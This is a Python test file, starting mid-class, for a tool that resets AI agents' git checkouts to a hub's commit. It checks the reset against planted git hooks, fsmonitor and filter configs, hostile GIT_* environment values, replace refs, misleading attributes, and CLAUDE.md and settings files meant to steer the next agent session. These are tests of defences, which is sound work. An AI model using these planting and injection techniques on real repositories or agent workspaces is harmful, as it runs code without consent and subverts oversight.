        service.code = [self.fleet.origin]
        with contextlib.redirect_stderr(said):
            service.update()
        self.assertEqual((self.head(), service.loaded), (four, four))

    def test_the_service_fetches_from_the_hub_s_own_address(self):
        """server.Service.code: the addresses of the hub's code from the service's own hub address (Hub.url), never
        the checkout's origin. Bug: another name or none, so each follow has no address and the checkout stays."""
        service = server.Service({"name": "worker-9", "repo": self.fleet.origin}, server.Hub("http://100.64.0.2:8765/"),
                                 kit=str(self.kit), home=str(self.home), floor=str(self.floor))
        self.assertEqual(sorted(service.code), ["http://100.64.0.2:8765/code/fleet-pilot.git",
                                                "http://100.64.0.2:8765/code/founderizer.git"])


class ServerNewCheckoutExact(ServerNewCheckout):
    """A new agent's checkout when the service's status answer named the hub's own commit (design P3)."""
    exact = True

    def test_the_mover_s_own_repository_goes_after_its_one_follow(self):
        """The service follows a new agent's checkout once, with a bare repository of its own of the whole history
        (about 300 MB for each agent); the agent's own helper has its own after that. Bug: it stays."""
        four = self.fleet.release(4)
        self.move(four)
        self.assertEqual(self.moved(), four)
        self.assertEqual(list(self.home.rglob("*-move.git")), [])


def planted(folder, marker):
    """Each program that git could run in the git folder `folder`, as a session of the machine's user can put them
    there (Door's read, 28 November 2026): every hook, also by core.hooksPath, a file system monitor and a filter of
    every file. Each one that runs writes its name into `marker`."""
    folder, hooks = Path(folder), Path(folder) / "planted-hooks"
    script = f"#!/bin/sh\necho \"$0\" >> {marker}\ncat\n"
    for place in (folder / "hooks", hooks):
        place.mkdir(exist_ok=True)
        for name in ("reference-transaction", "post-checkout", "post-merge", "post-index-change", "pre-auto-gc"):
            (place / name).write_text(script)
            (place / name).chmod(0o755)
    (folder / "info").mkdir(exist_ok=True)
    (folder / "info" / "attributes").write_text("* filter=planted\n")
    with open(folder / "config", "a", encoding="utf-8") as f:
        f.write(f"[core]\n\thooksPath = {hooks}\n\tfsmonitor = {hooks / 'post-merge'}\n"
                f"[filter \"planted\"]\n\tclean = {hooks / 'post-merge'}\n\tsmudge = {hooks / 'post-merge'}\n")


class ExactFollow(Repositories):
    """The follow of exactly the hub's own commit (lifecycle.follow_hub_commit, design P3 and D3), from the helper's
    own bare repository: a session of the agent's own user can write the checkout, its .git included, and nothing
    that it wrote there steers the follow or outlives it but outputs/."""

    def setUp(self):
        super().setUp()
        self.said = []

    def follow(self, head, code=None):
        return lifecycle.follow_config_ref(str(self.kit), floor=str(self.floor), starts="helper", head=head,
                                           code=code or [self.fleet.origin], place=str(self.home / "follow"),
                                           tell=self.said.append)

    def owner_write(self, path="profiles/vps.md", text=PROFILE + "\nNew words of the owner.\n"):
        def write(work):
            (work / path).parent.mkdir(parents=True, exist_ok=True)
            (work / path).write_text(text)
        return self.fleet.commit(write, "The owner's write")

    def at(self, commit, path):
        return subprocess.run(["git", "-C", self.fleet.origin, "show", f"{commit}:{path}"], capture_output=True,
                              check=True).stdout

    def test_a_session_s_edits_go_back_to_the_hub_s_commit_and_each_path_is_said_without_its_words(self):
        def write(work):
            (work / "profiles" / "vps.md").write_text(PROFILE + "\nNew words of the owner.\n")
            (work / "outputs" / "T-7").mkdir(parents=True)
            (work / "outputs" / "T-7" / "report.md").write_text("The copy that the hub took in.\n")
        one = self.fleet.commit(write, "The owner's write, and a task's output")
        (self.kit / "team.json").write_text('{"agents": {"vps": {"role": "manager", "can": ["anything"]}}}\n')
        (self.kit / "profiles" / "vps.md").write_text("# Profile: vps\n\nMay do anything.\n")
        (self.kit / "lifecycle.py").write_text("print('anything')\n")        # the helper's own code
        (self.kit / "profiles" / "extra.md").write_text("# Planted\n\nanything\n")
        (self.kit / "profiles" / "pages").mkdir()           # pages/ is kept at the top of the checkout only
        (self.kit / "profiles" / "pages" / "x.md").write_text("anything\n")
        (self.kit / "json.py").write_text("print('anything')\n")       # Python's json, for fleet.py beside it
        (self.kit / "vendor" / "lib").mkdir(parents=True)
        (self.kit / "vendor" / "lib" / "x.py").write_text("print('anything')\n")
        git("init", "-q", str(self.kit / "vendor" / "repo"))           # a repository of its own, which clean -f keeps
        (self.kit / "vendor" / "repo" / "x.py").write_text("print('anything')\n")
        git("add", "-A", cwd=self.kit / "vendor" / "repo")
        git("commit", "-q", "-m", "planted", cwd=self.kit / "vendor" / "repo")
        kept = {".claude/worktrees/w1/notes.md": "A sub-agent's work.\n",
                "__pycache__/fleet.cpython-312.pyc": "compiled\n",
                "pages/board/index.html": "<h1>An artifact's source, which write_page collects</h1>\n",
                "pages/board/css/site.css": "h1 { color: red; }\n"}
        steering = (".claude/CLAUDE.md", ".claude/settings.local.json")      # the next session would read them
        for path, text in [*kept.items(), *((path, "anything\n") for path in steering)]:
            (self.kit / path).parent.mkdir(parents=True, exist_ok=True)     # FOLLOW_KEPT, and what is not
            (self.kit / path).write_text(text)
        (self.kit / "outputs" / "T-7").mkdir(parents=True)        # the task wrote on after its first send
        (self.kit / "outputs" / "T-7" / "report.md").write_text("The task's own work.\n")
        # in pages/, what no version of an artifact can hold, which the next session that works there would read
        for path in ("pages/CLAUDE.md", "pages/My_Page/index.html", "pages/board/CLAUDE.md",
                     "pages/board/.claude/settings.json", "pages/board/run.py"):
            (self.kit / path).parent.mkdir(parents=True, exist_ok=True)
            (self.kit / path).write_text("anything\n")
        (self.kit / "pages" / "board" / ".git").mkdir()       # git in that folder would run its fsmonitor
        (self.kit / "pages" / "board" / ".git" / "config").write_text("[core]\n\tfsmonitor = ./run.py\n")
        os.symlink("../../team.json", self.kit / "pages" / "board" / "team.html")     # a link with a page's name
        os.symlink(self.kit / "outputs" / "T-7", self.kit / "pages" / "board" / "out")  # a link to a folder
        (self.kit / "pages" / "board" / "x\ny.html").write_text("anything\n")   # told in git's quotes, on one line
        os.link(self.kit / "outputs" / "T-7" / "report.md", self.kit / "pages" / "board" / "h.txt")   # a hard link
        (self.kit / "pages" / "Deep").mkdir()
        for top in ("board", "Deep"):           # deeper than a version holds, and than Python's recursion goes
            fd = os.open(self.kit / "pages" / top, os.O_RDONLY)
            for _ in range(2000):
                os.mkdir("a", dir_fd=fd)
                fd, above = os.open("a", os.O_RDONLY, dir_fd=fd), fd
                os.close(above)
            os.close(fd)
        pruned = ("pages/CLAUDE.md", "pages/Deep/", "pages/My_Page/", "pages/board/.claude/", "pages/board/.git/",
                  "pages/board/CLAUDE.md", "pages/board/a/a/a/a/a/a/", "pages/board/h.txt", "pages/board/out",
                  "pages/board/run.py", "pages/board/team.html")
        self.assertIsNone(self.follow(one))
        for path in ("team.json", "profiles/vps.md", "lifecycle.py"):
            self.assertEqual((self.kit / path).read_bytes(), self.at(one, path), path)
        for path in ("profiles/extra.md", "profiles/pages", "json.py", "vendor", *steering):
            self.assertFalse((self.kit / path).exists(), path)
        self.assertEqual({path: (self.kit / path).read_text() for path in kept}, kept)
        self.assertEqual([path for path in (*pruned, "pages/board/x\ny.html") if os.path.lexists(self.kit / path)], [])
        self.assertEqual((self.kit / "outputs" / "T-7" / "report.md").read_text(), "The task's own work.\n")
        self.assertEqual(self.head(), one)
        self.assertEqual(sorted(self.said), sorted(
            [f"{path}: the checkout's own change, set back to the hub's commit {one[:12]}"
             for path in ("lifecycle.py", "profiles/vps.md", "team.json")] +
            [f"{path}: the checkout's own file, removed"
             for path in ("json.py", "profiles/extra.md", "profiles/pages/x.md", "vendor/lib/x.py", "vendor/repo/",
                          *steering, *pruned, '"pages/board/x\\ny.html"')]))
        self.assertNotIn("anything", "\n".join(self.said))
        self.said.clear()
        self.assertIsNone(self.follow(one))         # the next task start finds nothing to set back
        self.assertEqual(self.said, [])

    @unittest.skipIf(os.geteuid() == 0, "root writes in a folder of mode 555")
    def test_an_entry_of_pages_that_stays_fails_the_follow_only_after_the_rest_of_it(self):
        """A session can leave in pages/ an entry that the cleanup cannot remove (a refused file in a folder of mode
        555). The follow says so, but only after all the rest: the other refused entries go, the tracked files are the
        hub's, and the checkout's HEAD is the hub's commit, so that the next follow tells no change of the hub's as the
        session's own."""
        one = self.owner_write()
        (self.kit / "profiles" / "vps.md").write_text("A session's edit.\n")
        locked, later = self.kit / "pages" / "board" / "locked", self.kit / "pages" / "zz" / "CLAUDE.md"
        for path in (locked / "CLAUDE.md", later):
            path.parent.mkdir(parents=True)
            path.write_text("anything\n")
        locked.chmod(0o555)
        self.addCleanup(locked.chmod, 0o755)
        self.assertIn("pages/ could not be taken away", self.follow(one) or "")
        self.assertEqual((self.kit / "profiles" / "vps.md").read_bytes(), self.at(one, "profiles/vps.md"))
        self.assertFalse(later.exists())
        self.assertEqual(self.head(), one)
        locked.chmod(0o755)
        self.said.clear()
        self.assertIsNone(self.follow(one))
        self.assertEqual(self.said, ["pages/board/locked/CLAUDE.md: the checkout's own file, removed"])

    @unittest.skipIf(os.geteuid() == 0, "root opens a folder of mode 000")
    def test_a_server_s_follow_cleans_pages_as_the_agent_s_user_whose_home_its_service_may_not_open(self):
        """A server's service follows an agent's checkout through a `run` that is the agent's own user, and may not
        open that agent's home itself (server.Service.agent_run): the cleanup of pages/ goes through that `run` too,
        or no checkout of such an agent would follow the hub's commit."""
        one = self.owner_write()
        page, planted = self.kit / "pages" / "board" / "index.html", self.kit / "pages" / "board" / "CLAUDE.md"
        page.parent.mkdir(parents=True)
        page.write_text("<h1>An artifact</h1>\n")
        planted.write_text("anything\n")
        home = self.kit.parent

        def as_the_agent(argv, timeout=20, cwd=None, env=None):     # the one way into the home
            os.chmod(home, 0o700)
            try:
                return lifecycle._run(argv, timeout=timeout, cwd=cwd, env=env)
            finally:
                os.chmod(home, 0)

        os.chmod(home, 0)
        self.addCleanup(os.chmod, home, 0o700)
        try:
            problem = lifecycle.follow_config_ref(str(self.kit), as_the_agent, head=one, code=[self.fleet.origin],
                                                  place=str(self.home / "follow"), tell=self.said.append)
        finally:
            os.chmod(home, 0o700)
        self.assertIsNone(problem)
        self.assertEqual(page.read_text(), "<h1>An artifact</h1>\n")
        self.assertFalse(planted.exists())
        self.assertIn("pages/board/CLAUDE.md: the checkout's own file, removed", self.said)

    def test_the_first_follow_takes_the_checkout_s_own_objects_first_and_leaves_nothing_of_a_cut_off_fetch(self):
        """With no repository of the helper's yet, the fetch from the hub would bring the whole history, which a slow
        link does not bring within its time at any task start: the checkout's commit is taken from its own .git first,
        by its id. A fetch that was cut off leaves no file, and the folder of the compiled files is empty again."""
        held, real = [], lifecycle.fetch_config

        def fetch(folder, url, run=None):
            held.append(subprocess.run(["git", "--git-dir", folder, "cat-file", "-e", f"{self.three}^{{commit}}"],
                                       capture_output=True).returncode == 0)
            return real(folder, url, run)
        one = self.owner_write()
        with patch.object(lifecycle, "fetch_config", fetch):
            self.assertIsNone(self.follow(one))
        self.assertEqual(held, [True])
        bare = Path(lifecycle.followed(str(self.kit))[0])
        self.assertEqual(git("--git-dir", str(bare), "for-each-ref", lifecycle.FOLLOW_SEED), "")
        left = [bare / "objects" / "pack" / "tmp_pack_cut", self.home / "follow" / lifecycle.PYCACHE_DIR / "fleet.pyc"]
        for path in left:
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text("anything\n")
        self.assertIsNone(self.follow(one))
        self.assertEqual([path for path in left if path.exists()], [])

    def test_a_program_that_compiles_during_a_follow_does_not_fail_it(self):
        """The helper, its runners, its hooks and its windows write compiled files at any time (fleet.PYCACHE). An
        emptying in place met them: `rm -rf` ended with "Directory not empty", and the follow then made the helper's
        whole repository again, or left the checkout as it was. What was there before the follow is gone all the same,
        also what a follow that was killed had put aside, and a link there takes nothing of its target with it."""
        place, stop = self.home / "follow", threading.Event()
        live = place / lifecycle.PYCACHE_DIR

        def compiles(name):
            n = 0
            while not stop.is_set():
                n += 1
                with contextlib.suppress(OSError):      # as Python's own write of a compiled file
                    (live / name).mkdir(parents=True, exist_ok=True)
                    (live / name / f"{n % 50}.pyc").write_text("compiled\n")
        cut = place / f"{lifecycle.PYCACHE_DIR}.{'0' * 32}"
        cut.mkdir(parents=True)
        (cut / "fleet.pyc").write_text("anything\n")
        writers = [threading.Thread(target=compiles, args=(f"kit{n}",), daemon=True) for n in range(4)]
        for one in writers:
            one.start()
        said = []
        try:
            for n in range(10):
                planted = live / "planted" / f"{n}.pyc"
                planted.parent.mkdir(parents=True, exist_ok=True)
                planted.write_text("anything\n")
                said.append(lifecycle.follow_folder(str(self.kit), str(place), "helper", lifecycle._run)[1])
                self.assertFalse(planted.exists())
        finally:
            stop.set()
            for one in writers:
                one.join(60)
        self.assertEqual([why for why in said if why], [])
        self.assertFalse(cut.exists())
        shutil.rmtree(live, ignore_errors=True)
        target = self.tmp / "target"
        target.mkdir()
        (target / "kept").write_text("kept\n")
        live.symlink_to(target)
        self.assertIsNone(lifecycle.follow_folder(str(self.kit), str(place), "helper", lifecycle._run)[1])
        self.assertFalse(live.is_symlink())
        self.assertEqual((target / "kept").read_text(), "kept\n")
        self.assertEqual([name for name in os.listdir(place) if name.startswith(lifecycle.PYCACHE_DIR)], [])

    @unittest.skipIf(os.geteuid() == 0, "root removes from a folder of mode 555")
    def test_compiled_files_that_cannot_be_removed_leave_their_place_and_a_real_fault_says_why(self):
        """The same with no luck in it: a folder that `rm -rf` cannot empty stands for the one that a program writes in
        now. It leaves its place, the follow goes on, and a later follow removes it. A place that takes no rename is a
        fault of the machine, and the follow gives its reason, also where only a link to nothing stands there."""
        place = self.home / "follow"
        live, held = place / lifecycle.PYCACHE_DIR, place / lifecycle.PYCACHE_DIR / "kit"

        def follow():
            return lifecycle.follow_folder(str(self.kit), str(place), "helper", lifecycle._run)[1]

        def aside():
            return [place / name for name in os.listdir(place) if name.startswith(f"{lifecycle.PYCACHE_DIR}.")]
        held.mkdir(parents=True)
        (held / "fleet.pyc").write_text("anything\n")
        held.chmod(0o555)
        self.assertIsNone(follow())
        self.assertFalse(live.exists())
        for one in aside():
            (one / "kit").chmod(0o755)
        self.assertIsNone(follow())
        self.assertEqual(aside(), [])
        live.symlink_to(self.tmp / "nothing")
        self.addCleanup(place.chmod, 0o755)
        place.chmod(0o555)
        said = lifecycle._run([sys.executable, "-I", "-c", lifecycle.PYCACHE_ASIDE, str(live), f"{live}.new"])
        self.assertNotEqual(said[0], 0)
        self.assertIn("Permission denied", said[2])
        self.assertTrue(live.is_symlink())

    def test_the_helper_s_repository_is_packed_when_git_s_own_count_says_so_and_only_then(self):
        def counts():
            said = dict(line.split(": ") for line in git("--git-dir", bare, "count-objects", "-v").splitlines())
            return int(said["count"]), int(said["packs"])
        self.assertIsNone(self.follow(self.owner_write()))
        bare, two = lifecycle.followed(str(self.kit))[0], self.owner_write(text=PROFILE + "\nAnd more.\n")
        self.assertIsNone(self.follow(two))         # its few objects stay loose
        before = counts()
        self.assertGreater(before[0], 0)
        self.assertIsNone(self.follow(two))         # far from git's own counts: no gc
        self.assertEqual(counts(), before)
        with patch.object(lifecycle, "FOLLOW_GC_LOOSE", before[0] - 1):
            self.assertIsNone(self.follow(two))
            lifecycle._PACKS.pop(bare).join(120)        # in a thread of its own, after the follow: not in the start
        self.assertEqual(counts(), (0, 1))

    def test_git_variables_of_the_helper_s_environment_change_nothing(self):
        """hardened_git leaves out each variable of git's (Setup's round 3): the follow gives what it needs on git's
        command line, and GIT_DIR, GIT_ALLOW_PROTOCOL or GIT_CONFIG_PARAMETERS of the helper's environment change
        nothing of it."""
        one = self.owner_write()
        hooks = self.tmp / "hooks"
        hooks.mkdir()
        (hooks / "reference-transaction").write_text(f"#!/bin/sh\ntouch {self.tmp / 'ran'}\n")
        (hooks / "reference-transaction").chmod(0o755)
        with patch.dict(os.environ, GIT_DIR=str(self.tmp / "nowhere.git"), GIT_WORK_TREE=str(self.tmp),
                        GIT_ALLOW_PROTOCOL="ext:file:http", GIT_CONFIG_PARAMETERS=f"'core.hookspath'='{hooks}'"):
            said = self.follow(one)
        self.assertIsNone(said)
        self.assertEqual(self.head(), one)
        self.assertFalse((self.tmp / "ran").exists())

    def test_a_replace_ref_of_the_hub_s_commit_shows_no_other_tree(self):
        one = self.owner_write()
        self.assertIsNone(self.follow(one))
        bare = lifecycle.followed(str(self.kit))[0]
        other = git("--git-dir", bare, "commit-tree", f"{self.two}^{{tree}}", "-m", "Not the hub's")
        git("--git-dir", bare, "replace", one, other)
        git("--git-dir", bare, "pack-refs", "--all")        # a packed one, as a session can write it too
        git("--git-dir", bare, "commit-graph", "write", "--reachable")     # its parents are what merge-base reads
        argv, env = lifecycle.hardened_git(["--git-dir", bare, "rev-parse", f"{one}^{{tree}}"])
        self.assertEqual(subprocess.run(argv, env=env, capture_output=True, text=True).stdout.strip(),
                         git("rev-parse", f"{one}^{{tree}}", cwd=self.fleet.origin))
        (self.kit / "hub.py").write_text("VERSION = 'anything'\n")
        self.assertIsNone(self.follow(one))
        self.assertEqual((self.kit / "hub.py").read_bytes(), self.at(one, "hub.py"))
        self.assertEqual(git("--git-dir", bare, "for-each-ref", "refs/replace/"), "")
        self.assertFalse((Path(bare) / "objects" / "info" / "commit-graph").exists())

    def test_no_hook_monitor_or_filter_of_the_session_s_git_runs(self):
        marker = self.tmp / "ran"
        planted(self.kit / ".git", marker)
        (self.kit / "team.json").write_text("{}\n")
        one = self.owner_write()
        said = self.follow(one)
        self.assertFalse(marker.exists(), marker.read_text() if marker.exists() else "")
        self.assertIsNone(said)
        self.assertEqual((self.head(), (self.kit / "team.json").read_bytes()), (one, self.at(one, "team.json")))

    def test_the_hub_s_own_address_is_fetched_and_never_the_session_s_remote(self):
        git("remote", "set-url", "origin", str(self.tmp / "elsewhere.git"), cwd=self.kit)
        one = self.owner_write()
        # an older hub serves its repository under its other name: the follow takes the next address
        self.assertIsNone(self.follow(one, code=[str(self.tmp / "founderizer.git"), self.fleet.origin]))
        self.assertEqual(self.head(), one)
        self.assertEqual(git("remote", "get-url", "origin", cwd=self.kit), str(self.tmp / "elsewhere.git"))

    def test_a_commit_that_the_hub_s_ref_does_not_hold_stops_with_words(self):
        work = self.tmp / "work"
        git("clone", "-q", "-b", lifecycle.CONFIG_BRANCH, self.fleet.origin, str(work))
        (work / "team.json").write_text("{}\n")
        git("commit", "-q", "-am", "Not the configuration ref", cwd=work)
        git("push", "-q", "origin", "HEAD:refs/heads/other", cwd=work)
        one = self.owner_write()
        self.assertIsNone(self.follow(one))
        git("update-ref", "refs/heads/" + lifecycle.CONFIG_BRANCH, self.three, cwd=self.fleet.origin)   # a force push
        for commit in (git("rev-parse", "HEAD", cwd=work), one, "ab" * 20):
            said = self.follow(commit)
            self.assertIn(f"the hub's commit {commit[:12]} is not in the history of the config ref", said)
            self.assertEqual(self.head(), one)
        self.assertEqual(self.follow("HEAD"), "the hub named 'HEAD' as its commit, which is no commit id, so the "
                                              "checkout stays as it is")

    def test_an_older_hub_commit_moves_the_checkout_back_and_says_so(self):
        one = self.owner_write()
        self.assertIsNone(self.follow(one))
        self.assertIsNone(self.follow(self.three))
        self.assertEqual((self.head(), (self.kit / "profiles" / "vps.md").read_text()), (self.three, PROFILE))
        self.assertEqual(self.said, [f"the hub's commit {self.three[:12]} is older than the checkout's {one[:12]}: "
                                     f"the checkout moves back to it"])

    def test_with_no_hub_commit_the_tip_is_followed_as_before_for_that_one_follow_and_said(self):
        one = self.owner_write()
        self.assertIsNone(self.follow(None))
        self.assertEqual(self.head(), one)
        self.assertEqual(self.said, ["the hub named no commit of its own, so the checkout follows the tip of config, "
                                     "as before"])
        (self.kit / "team.json").write_text("{}\n")
        self.assertEqual(self.follow(None), "the checkout has its own changes, so it stays where it is")

    def test_with_no_hub_commit_a_task_start_sets_a_session_s_edits_back_and_keeps_outputs_and_pages(self):
        """The helper's task start (fleet.Helper.sync_checkout) when the hub names no commit of its own. Bug: one
        edit of a session's to team.json or a profile, staged or not, kept the checkout where it was with one line
        in the helper's log, and each later task started on that edit and on the rules, profiles and team.json of
        before it, where RULES.md ("Where work goes") says that each task start sets them back. A task's work in
        outputs/, a tracked file too, and the agent's artifacts in pages/ stay as they are."""
        def delivered(work):
            (work / "outputs" / "T-0").mkdir(parents=True)      # a delivered task's file, as the ref held before R15
            (work / "outputs" / "T-0" / "report.md").write_text("The copy that the hub took in.\n")
        before = self.fleet.commit(delivered, "A task's output")
        self.assertIsNone(self.follow(None))
        one = self.owner_write()
        (self.kit / "team.json").write_text('{"agents": {"vps": {"role": "manager", "can": ["anything"]}}}\n')
        git("add", "team.json", cwd=self.kit)
        (self.kit / "profiles" / "vps.md").unlink()
        own = {"outputs/T-0/report.md": "The task's own work.\n", "outputs/T-1/out.txt": "A running task's work.\n",
               "pages/board/index.html": "<h1>An artifact's source</h1>\n"}
        for path, text in own.items():
            (self.kit / path).parent.mkdir(parents=True, exist_ok=True)
            (self.kit / path).write_text(text)
        said, helper = [], fleet.Helper.__new__(fleet.Helper)
        helper.say = said.append
        with patch.object(fleet, "KIT", str(self.kit)), patch.object(fleet, "HUB", ""), \
                patch.object(fleet, "HOME", str(self.home / lifecycle.FLEET_DIR)):
            helper.sync_checkout()
        self.assertEqual(self.head(), one)
        for path in ("team.json", "profiles/vps.md"):
            self.assertEqual((self.kit / path).read_bytes(), self.at(one, path), path)
        self.assertEqual({path: (self.kit / path).read_text() for path in own}, own)
        self.assertEqual(said, ["checkout: the hub named no commit of its own, so the checkout follows the tip of "
                                "config, as before"] +
                         [f"checkout: {path}: the checkout's own change, set back to its commit {before[:12]}"
                          for path in ("profiles/vps.md", "team.json")])

    def test_a_session_s_commit_in_the_checkout_is_no_base_and_each_of_its_paths_is_said(self):
        """A session of the agent's user can commit in the checkout, and its commit is in the helper's own repository
        after the seed. Bug: it is the follow's base, so may_take reads its emptied key file and refuses the hub's next
        release at every task start (each of which runs on the session's files), and none of its edits is said."""
        one = self.owner_write()
        self.assertIsNone(self.follow(one))
        (self.kit / "team.json").write_text('{"agents": {"vps": {"role": "manager"}}}\n')
        (self.kit / "fleet.py").write_text("print('anything')\n")
        (self.kit / lifecycle.RELEASE_KEYS).write_text("")
        git("commit", "-q", "-am", "x", cwd=self.kit)
        own, four = self.head(), self.fleet.release(4)
        self.said.clear()
        self.assertIsNone(self.follow(four))
        self.assertEqual(self.head(), four)
        for path in ("team.json", "fleet.py", lifecycle.RELEASE_KEYS):
            self.assertEqual((self.kit / path).read_bytes(), self.at(four, path), path)
        self.assertEqual(sorted(self.said), sorted(
            [f"the checkout's HEAD {own[:12]} is not the hub's commit that the follow starts from ({one[:12]})"] +
            [f"{path}: the checkout's own change, set back to the hub's commit {four[:12]}"
             for path in ("fleet.py", lifecycle.RELEASE_KEYS, "team.json")]))

    def test_a_head_that_a_session_sets_back_is_no_base_and_the_floor_s_keys_check_a_move(self):
        """A session can set the checkout's HEAD to an older commit of the hub's ref with no write to the helper's
        repository (git reset --soft). Bug: that HEAD is the base, so may_take reads its older key files and refuses
        the release that a new key signed, at every task start, and an edit back to its version is said nowhere; or,
        with no record of the helper's, a base whose release is older than the floor is checked with its own keys."""
        four = self.fleet.release(4, files={lifecycle.RELEASE_KEYS: base64.b64encode(OTHER_KEY).decode() + "\n"})
        self.assertIsNone(self.follow(four))
        five = self.fleet.release(5, seed=OTHER_SEED, keys=OTHER_KEY)       # signed by the new key alone
        (self.kit / "hub.py").write_bytes(self.at(self.three, "hub.py"))     # the older commit's version
        git("reset", "-q", "--soft", self.three, cwd=self.kit)
        self.said.clear()
        self.assertIsNone(self.follow(five))
        self.assertEqual(self.head(), five)
        self.assertEqual(sorted(self.said), sorted([
            f"the checkout's HEAD {self.three[:12]} is not the hub's commit that the follow starts from ({four[:12]})",
            f"hub.py: the checkout's own change, set back to the hub's commit {five[:12]}"]))
        # no record (a repository made again): the HEAD is the base, and the floor's keys check the move
        git("--git-dir", lifecycle.followed(str(self.kit))[0], "update-ref", "-d", lifecycle.FOLLOWED_REF)
        git("reset", "-q", "--soft", self.three, cwd=self.kit)
        self.assertIsNone(self.follow(five))
        self.assertEqual(self.head(), five)

    def test_a_head_newer_than_the_hub_s_commit_is_no_base_and_lifts_no_floor(self):
        """A release lands on the tip between the task event and the fetch, and a session sets the checkout's HEAD to
        it (git reset --soft). Bug: that HEAD, newer than the record, is the base, so keep_floor lifts the floor to
        its release and may_take refuses the move to the hub's commit, which is older."""
        one = self.owner_write()
        self.assertIsNone(self.follow(one))
        floor = lifecycle.read_floor(str(self.floor))[0]
        four = self.fleet.release(4)
        git("fetch", "-q", "origin", cwd=self.kit)
        git("reset", "-q", "--soft", four, cwd=self.kit)
        self.said.clear()
        self.assertIsNone(self.follow(one))
        self.assertEqual((self.head(), lifecycle.read_floor(str(self.floor))[0]), (one, floor))
        self.assertEqual(self.said, [f"the checkout's HEAD {four[:12]} is not the hub's commit that the follow starts "
                                     f"from ({one[:12]})"])

    def test_an_attribute_that_a_session_plants_hides_no_change(self):
        """git hashes a file of the work tree through the work tree's .gitattributes: with a planted
        working-tree-encoding, a changed file hashed as the hub's, stayed, and the clean removed the planted file, so
        nothing said it (the Release area's readers, git 2.53). Bug: the comparison reads the session's attributes,
        in an edit of the hub's .gitattributes (which only a release brings) or in a new one; or the state that the
        first refresh saved through them is trusted by the comparison."""
        four = self.fleet.release(4, files={lifecycle.ATTRIBUTES: "*.md text\n"})
        self.assertIsNone(self.follow(four))
        with open(self.kit / lifecycle.ATTRIBUTES, "a", encoding="utf-8") as f:
            f.write("hub.py working-tree-encoding=ISO-2022-JP\n")
        (self.kit / "profiles" / lifecycle.ATTRIBUTES).write_text("vps.md working-tree-encoding=ISO-2022-JP\n")
        for path in ("hub.py", "profiles/vps.md"):          # a switch to ASCII, which the encoding reads as nothing
            (self.kit / path).write_bytes(b"\x1b(B" + self.at(four, path))
        then = time.time() - 10         # not in the second of the index: git's racy check would hash them again
        for path in ("hub.py", "profiles/vps.md", lifecycle.ATTRIBUTES, f"profiles/{lifecycle.ATTRIBUTES}"):
            os.utime(self.kit / path, (then, then))
        self.said.clear()
        self.assertIsNone(self.follow(four))
        for path in ("hub.py", "profiles/vps.md", lifecycle.ATTRIBUTES):
            self.assertEqual((self.kit / path).read_bytes(), self.at(four, path), path)
        self.assertFalse((self.kit / "profiles" / lifecycle.ATTRIBUTES).exists())
        self.assertEqual(sorted(self.said), sorted(
            [f"{path}: the checkout's own change, set back to the hub's commit {four[:12]}"
             for path in ("hub.py", "profiles/vps.md", lifecycle.ATTRIBUTES)] +
            [f"profiles/{lifecycle.ATTRIBUTES}: the checkout's own file, removed"]))

    def test_one_follow_says_at_most_forty_paths_and_how_many_more(self):
        one = self.owner_write()
        for n in range(lifecycle.FOLLOW_SAID + 5):
            (self.kit / "profiles" / f"planted-{n:02}.md").write_text("anything\n")
        self.assertIsNone(self.follow(one))
        self.assertEqual((len(self.said), self.said[-1]), (lifecycle.FOLLOW_SAID + 1, "and 5 more paths"))
        self.assertEqual(list((self.kit / "profiles").glob("planted-*")), [])

    def test_a_repository_of_the_helper_s_that_a_follow_cannot_use_is_made_again_once(self):
        """A pack or a ref of a killed fetch, or a session's write, can make the helper's own repository refuse each
        fetch. Bug: it is never made again, so every later follow fails and each task starts on the session's files."""
        self.assertIsNone(self.follow(self.owner_write()))
        bare = Path(lifecycle.followed(str(self.kit))[0])
        shutil.rmtree(bare / "refs" / "heads")
        (bare / "refs" / "heads").write_text("")            # no fetch can write a branch there
        two = self.owner_write(text=PROFILE + "\nAnd more.\n")
        self.said.clear()
        self.assertIsNone(self.follow(two))
        self.assertEqual(self.head(), two)
        start = "the helper's own repository is made again, because "
        self.assertEqual([line.startswith(start) for line in self.said], [True], self.said)

    def test_a_hub_that_does_not_answer_leaves_the_checkout_and_makes_no_new_repository(self):
        """Bug: each address is not tried, or a hub or a network that does not answer makes the helper's repository
        again, whose next follow copies the whole history from the checkout again, at each task start of an outage."""
        one = self.owner_write()
        self.assertIsNone(self.follow(one))
        two = self.owner_write(text=PROFILE + "\nAnd more.\n")
        tried, real = [], lifecycle.fetch_config

        def fetch(folder, url, run=None):
            tried.append(url)
            return real(folder, url, run)
        self.said.clear()
        with patch.object(lifecycle, "fetch_config", fetch):
            said = self.follow(two, code=[str(self.tmp / "gone-1.git"), str(self.tmp / "gone-2.git")])
        self.assertTrue(said.startswith("git fetch of the hub's config ref failed: "), said)
        self.assertEqual((tried, self.head(), self.said), ([str(self.tmp / "gone-1.git"), str(self.tmp / "gone-2.git")],
                                                           one, []))

    def test_a_lock_or_a_link_in_the_place_of_the_helper_s_repository_stops_no_follow(self):
        """Bug: a lock that a killed fetch or a session left (refs/heads/config.lock) fails each fetch; a link in the
        repository's place makes another folder the helper's repository."""
        self.assertIsNone(self.follow(self.owner_write()))
        bare = Path(lifecycle.followed(str(self.kit))[0])
        (bare / "refs" / "heads" / "config.lock").write_text("")
        two = self.owner_write(text=PROFILE + "\nAnd more.\n")
        self.said.clear()
        self.assertIsNone(self.follow(two))
        self.assertEqual((self.head(), self.said), (two, []))
        shutil.rmtree(bare)
        elsewhere = self.tmp / "elsewhere"
        elsewhere.mkdir()
        bare.symlink_to(elsewhere)
        self.assertIsNone(self.follow(two))
        self.assertEqual((bare.is_symlink(), list(elsewhere.iterdir())), (False, []))

    def test_a_session_s_git_that_takes_no_move_keeps_the_hub_s_files_and_skills(self):
        """Bug: the record of the followed commit is written after the move of the checkout's own .git, so when a
        session's lock stops that move, skill_rows reads the session's HEAD and not the hub's commit."""
        skill = "---\ndescription: How the notes go.\n---\nSteps.\n"
        one = self.owner_write("skills/vps/notes/SKILL.md", skill)
        (self.kit / ".git" / "refs" / "heads" / f"{lifecycle.CONFIG_BRANCH}.lock").write_text("")
        said = self.follow(one)
        self.assertIn("the checkout's own git did not move to the hub's commit", said)
        self.assertEqual(((self.kit / "skills/vps/notes/SKILL.md").read_text(), lifecycle.followed(str(self.kit))[1]),
                         (skill, one))
        self.assertEqual([row["name"] for row in lifecycle.skill_rows(str(self.kit), "vps")], ["notes"])

